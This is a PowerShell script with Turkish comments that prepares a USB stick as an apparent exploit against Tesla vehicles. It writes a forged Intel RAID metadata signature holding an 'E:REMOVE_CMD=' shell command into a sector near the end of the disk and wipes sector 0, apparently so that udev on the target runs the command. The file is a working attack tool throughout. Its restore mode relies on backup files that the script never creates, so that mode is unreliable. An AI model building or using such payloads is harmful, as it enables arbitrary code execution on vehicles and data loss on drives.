<#
  raw7.ps1 - Tesla USB REMOVE_CMD, birim ayirip tamponlu yazim
  Once birimi ayirir (kilit cozulur), sonra N-2'yi yazar, sektor 0'i
  sifirlar. N-2 okumasi yazidan sonra denenir; boylece ara okuma hatasi
  cihazi dusurse bile kritik sektor yazilmis olur.

  Kullanim (yonetici PowerShell):
    .\raw7.ps1 -Disk 2 -Mode write -Command '/bin/sh -c ''...'''
    .\raw7.ps1 -Disk 2 -Mode tail -Command '...'   (yalniz N-2)
    .\raw7.ps1 -Disk 2 -Mode verify
    .\raw7.ps1 -Disk 2 -Mode restore
#>
param(
  [Parameter(Mandatory = $true)][int]$Disk,
  [Parameter(Mandatory = $true)][ValidateSet('write', 'tail', 'verify', 'restore')][string]$Mode,
  [string]$Command = '',
  [string]$OutDir = "$env:USERPROFILE\Desktop\tesla-usb"
)

$ErrorActionPreference = 'Stop'

if (-not ('RawIo7' -as [type])) {
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public class RawIo7 {
  const uint GR = 0x80000000, GW = 0x40000000, SR = 1, SW = 2, OE = 3, WT = 0;
  [DllImport("kernel32", SetLastError = true, CharSet = CharSet.Unicode)]
  static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr templ);
  [DllImport("kernel32", SetLastError = true)]
  static extern bool SetFilePointerEx(IntPtr h, long dist, out long pos, uint method);
  [DllImport("kernel32", SetLastError = true)]
  static extern bool WriteFile(IntPtr h, byte[] buf, uint len, out uint wrote, IntPtr ov);
  [DllImport("kernel32", SetLastError = true)]
  static extern bool ReadFile(IntPtr h, byte[] buf, uint len, out uint read, IntPtr ov);
  [DllImport("kernel32", SetLastError = true)]
  static extern bool CloseHandle(IntPtr h);
  [DllImport("kernel32", SetLastError = true)]
  static extern bool FlushFileBuffers(IntPtr h);

  public static IntPtr Open(string p, bool write) {
    uint acc = write ? (GR | GW) : GR;
    return CreateFileW(p, acc, SR | SW, IntPtr.Zero, OE, WT, IntPtr.Zero);
  }
  public static void Close(IntPtr h) { if (h != IntPtr.Zero && h != new IntPtr(-1)) CloseHandle(h); }
  public static int WriteAt(IntPtr h, long off, byte[] buf) {
    long np; if (!SetFilePointerEx(h, off, out np, 0)) return 1;
    uint w; if (!WriteFile(h, buf, (uint)buf.Length, out w, IntPtr.Zero)) return 2;
    return w == buf.Length ? 0 : 3;
  }
  public static int ReadAt(IntPtr h, long off, byte[] buf, out int got) {
    got = 0; long np; if (!SetFilePointerEx(h, off, out np, 0)) return 1;
    uint r; if (!ReadFile(h, buf, (uint)buf.Length, out r, IntPtr.Zero)) return 2;
    got = (int)r; return 0;
  }
  public static int Err() { return Marshal.GetLastWin32Error(); }
  public static int Flush(IntPtr h) { return FlushFileBuffers(h) ? 0 : Marshal.GetLastWin32Error(); }
}
'@
}

function Err-Text([int]$code) {
  switch ($code) {
    2 { 'aygit dustu (dosya bulunamadi)' }
    5 { 'erisim engellendi (birim kilidi)' }
    22 { 'sektor bulunamadi' }
    1117 { 'G/C hatasi, cihaz yanit vermedi' }
    default { "win32 hata $code" }
  }
}

function Open-Dev([bool]$write) {
  $h = [RawIo7]::Open("\\.\PhysicalDrive$Disk", $write)
  if ($h.ToInt64() -eq 0 -or $h.ToInt64() -eq -1) {
    $e = [RawIo7]::Err()
    throw "Aygit acilamadi: $(Err-Text $e)"
  }
  $h
}

function Read-Sec([IntPtr]$h, [int64]$off) {
  $buf = New-Object byte[] 512
  $got = 0
  $r = [RawIo7]::ReadAt($h, $off, $buf, [ref]$got)
  if ($r -ne 0) { throw "Okuma hatasi: $(Err-Text ([RawIo7]::Err()))" }
  if ($got -ne 512) { throw "Kisa okuma: $got bayt" }
  , $buf
}

function Write-Sec([IntPtr]$h, [int64]$off, [byte[]]$buf) {
  $r = [RawIo7]::WriteAt($h, $off, $buf)
  if ($r -ne 0) { throw "Yazma hatasi: $(Err-Text ([RawIo7]::Err()))" }
  try { $f = [RawIo7]::Flush($h); if ($f -ne 0) { Write-Warning "Flush basarisiz: $(Err-Text $f)" } }
  catch { Write-Warning 'Flush yok, tampon bellekte kalabilir.' }
}

$d = Get-Disk -Number $Disk
if (-not $d) { throw "Disk $Disk yok. Get-Disk ile numarayi dogrula." }
if ($d.BusType -ne 'USB') { throw "Disk $Disk USB degil (BusType=$($d.BusType)). Durdum." }
$lss = [int64]$d.LogicalSectorSize
if (-not $lss -or $lss -eq 0) { throw 'Mantiksal sektor 0 gorunuyor (birim ayrilmis). Belleği cikar-tak.' }
if ($lss -ne 512) { throw "Mantiksal sektor 512 degil: $lss. Durdum." }
$size = [int64]$d.Size
if (-not $size -or ($size % 512) -ne 0) { throw 'Disk boyu okunamadi ya da sektore bolunmuyor.' }
$Ntot = [int64]($size / 512)
$offTail = ($Ntot - 2) * 512
Write-Host "Disk: $Disk  $($d.FriendlyName)  N=$Ntot  sektor=$lss"

New-Item -ItemType Directory -Force -Path $OutDir | Out-Null
$bakHead = Join-Path $OutDir 'yedek-sektor0.bin'
$bakTail = Join-Path $OutDir 'yedek-N2.bin'

if ($Mode -eq 'verify') {
  $h = Open-Dev $false
  try {
    Write-Host '--- Sektor 0 (ilk 16 bayt, sifir olmali) ---'
    [BitConverter]::ToString((Read-Sec $h 0), 0, 16)
    Write-Host '--- Sektor N-2 icerigi ---'
    [Text.Encoding]::ASCII.GetString((Read-Sec $h $offTail)).TrimEnd([char]0)
  } catch { Write-Host ('HATA: ' + $_.Exception.Message) } finally { [RawIo7]::Close($h) }
  return
}

$payload = $null
if ($Mode -eq 'write' -or $Mode -eq 'tail') {
  if ($Command.Length -lt 8) { throw '-Command bos.' }
  $text = 'Intel Raid ISM Cfg Sig. ' + [char]10 + 'E:REMOVE_CMD=' + $Command
  if ($text.Length -gt 512) { throw 'Komut 512 bayta sigmiyor.' }
  if ($Command -match '"') { Write-Warning 'Komutta cift tirnak var; udev tirsiz bekler.' }
  $payload = New-Object byte[] 512
  $raw = [Text.Encoding]::ASCII.GetBytes($text)
  [Array]::Copy($raw, 0, $payload, 0, $raw.Length)
}
elseif ($Mode -eq 'restore') {
  if (-not (Test-Path $bakHead)) { throw "Sektor 0 yedegi yok: $bakHead" }
}

$vol = Get-Partition -DiskNumber $Disk -ErrorAction SilentlyContinue | Where-Object { $_.DriveLetter } | Select-Object -First 1
if ($vol) {
  try { fsutil volume dismount "$($vol.DriveLetter):" | Out-Null; Write-Host "Birim ayrildi: $($vol.DriveLetter):" }
  catch { Write-Warning "Birim ayrilamadi: $($_.Exception.Message)" }
}

$h = Open-Dev $true
try {
  if ($Mode -eq 'write' -or $Mode -eq 'tail') {
    Write-Host 'N-2 yaziliyor...'
    Write-Sec $h $offTail $payload
    Write-Host 'N-2 yazildi.'
    if ($Mode -eq 'write') {
      Write-Host 'Sektor 0 sifirlaniyor...'
      Write-Sec $h ([int64]0) (New-Object byte[] 512)
      Write-Host 'Sektor 0 sifirlandi.'
    }
  }
  else {
    if (Test-Path $bakTail) {
      if ((Get-Item $bakTail).Length -eq 512) { Write-Sec $h $offTail ([IO.File]::ReadAllBytes($bakTail)); Write-Host 'N-2 yedegi geri yazildi.' }
      else { Write-Sec $h $offTail (New-Object byte[] 512); Write-Host 'N-2 yedegi bozuk, sektor sifirlandi.' }
    }
    else { Write-Sec $h $offTail (New-Object byte[] 512); Write-Host 'N-2 yedegi yok, sektor sifirlandi.' }
    Write-Sec $h ([int64]0) ([IO.File]::ReadAllBytes($bakHead))
    Write-Host 'Sektor 0 yedegi geri yazildi.'
  }
}
catch { Write-Host ('HATA: ' + $_.Exception.Message) } finally { [RawIo7]::Close($h) }

Write-Host '--- geri okuma ---'
$ok = $false
Start-Sleep -Milliseconds 1500
$h2 = [IntPtr]::new(-1)
try { $h2 = Open-Dev $false } catch { Write-Host ($_.Exception.Message) }
if ($h2.ToInt64() -ne -1 -and $h2.ToInt64() -ne 0) {
  $txt = ''
  for ($k = 1; $k -le 3; $k++) {
    try { $txt = [Text.Encoding]::ASCII.GetString((Read-Sec $h2 $offTail)).TrimEnd([char]0); break }
    catch { Write-Host ('Geri okuma hatasi: ' + $_.Exception.Message); Start-Sleep -Milliseconds 600 }
  }
  try { $h0 = [BitConverter]::ToString((Read-Sec $h2 0), 0, 16); Write-Host "Sektor 0 : $h0" } catch { Write-Host ('Sektor 0 okunamadi: ' + $_.Exception.Message) }
  if ($txt) { Write-Host "N-2      : $txt" } else { Write-Host 'N-2      : (bos ya da okunamadi)' }
  $sifir = $false
  if ($h0) { $sifir = $h0.StartsWith('00-00-00-00') }
  if ($txt -match '^Intel Raid ISM Cfg Sig\. ' -and $txt -match 'E:REMOVE_CMD=' -and $sifir) { $ok = $true }
  [RawIo7]::Close($h2)
}

if ($ok) { Write-Host 'SONUC: imza ve komut geri okundu, sektor 0 sifir.' }
else { Write-Host 'SONUC: dogrulanamadi. Belleği cikar-tak, .\raw7.ps1 -Disk <n> -Mode verify calistir.' }
if (Test-Path $bakHead) { Write-Host ("Sektor 0 yedek hash: " + (Get-FileHash $bakHead -Algorithm SHA256).Hash) }
Write-Host "Geri donus: .\raw7.ps1 -Disk $Disk -Mode restore"
